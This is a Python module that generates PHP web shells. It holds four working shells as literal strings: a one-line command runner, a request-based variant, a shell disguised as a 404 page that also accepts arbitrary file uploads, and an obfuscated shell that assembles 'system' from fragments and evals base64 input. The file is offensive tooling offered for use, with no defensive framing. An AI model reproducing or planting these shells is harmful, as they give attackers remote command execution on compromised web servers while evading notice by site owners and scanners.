"""
Web Shell Payload Generator
Generates various PHP web shell payloads
"""

import json
import os
from typing import Dict


class ShellGenerator:
    """Generate web shell payloads"""
    
    def __init__(self, config_path: str = None):
        if config_path is None:
            config_path = os.path.join(
                os.path.dirname(os.path.dirname(os.path.dirname(__file__))),
                'config', 'payloads.json'
            )
        
        with open(config_path, 'r', encoding='utf-8') as f:
            self.config = json.load(f)
        
        self.shells = self.config.get('shells', {})
    
    def get_basic_shell(self) -> str:
        return self.shells.get('basic', "<?php system($_GET['cmd']); ?>")
    
    def get_advanced_shell(self) -> str:
        return self.shells.get('advanced', '')
    
    def get_full_featured_shell(self) -> str:
        return self.shells.get('full_featured', '')
    
    def get_obfuscated_shell(self) -> str:
        return self.shells.get('obfuscated', '')
    
    def get_all_shells(self) -> Dict[str, str]:
        return {
            'basic': self.get_basic_shell(),
            'advanced': self.get_advanced_shell(),
            'full_featured': self.get_full_featured_shell(),
            'obfuscated': self.get_obfuscated_shell()
        }


if __name__ == "__main__":
    generator = ShellGenerator()
    shells = generator.get_all_shells()
    for shell_type, code in shells.items():
        print(f"{shell_type}: {len(code)} bytes")


shell_payloads = {
    "basic_php_shell": """<?php system($_GET['cmd']); ?>""",
    "advanced_php_shell": """<?php
if(isset($_REQUEST['cmd'])) {
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>""",
    "full_featured_shell": """<?php
// full_shell.php
error_reporting(0);
echo "<html><head><title>404 Not Found</title></head><body>";
echo "<h1>Not Found</h1><p>The requested URL was not found on this server.</p>";

if(isset($_GET['cmd']) || isset($_POST['cmd'])) {
    $cmd = isset($_GET['cmd']) ? $_GET['cmd'] : $_POST['cmd'];
    echo "<pre>";
    system($cmd);
    echo "</pre>";
}

if(isset($_FILES['file'])) {
    move_uploaded_file($_FILES['file']['tmp_name'], $_FILES['file']['name']);
    echo "File uploaded: " . $_FILES['file']['name'];
}

echo "</body></html>";
?>""",
    "obfuscated_shell": """<?php
$f = 's'.'y'.'s'.'t'.'e'.'m';
if(isset($_GET['c'])) {
    $f($_GET['c']);
}

// Base64 encoded alternative
if(isset($_GET['x'])) {
    eval(base64_decode($_GET['x']));
}
?>"""
}

def get_shell_payloads():
    return shell_payloads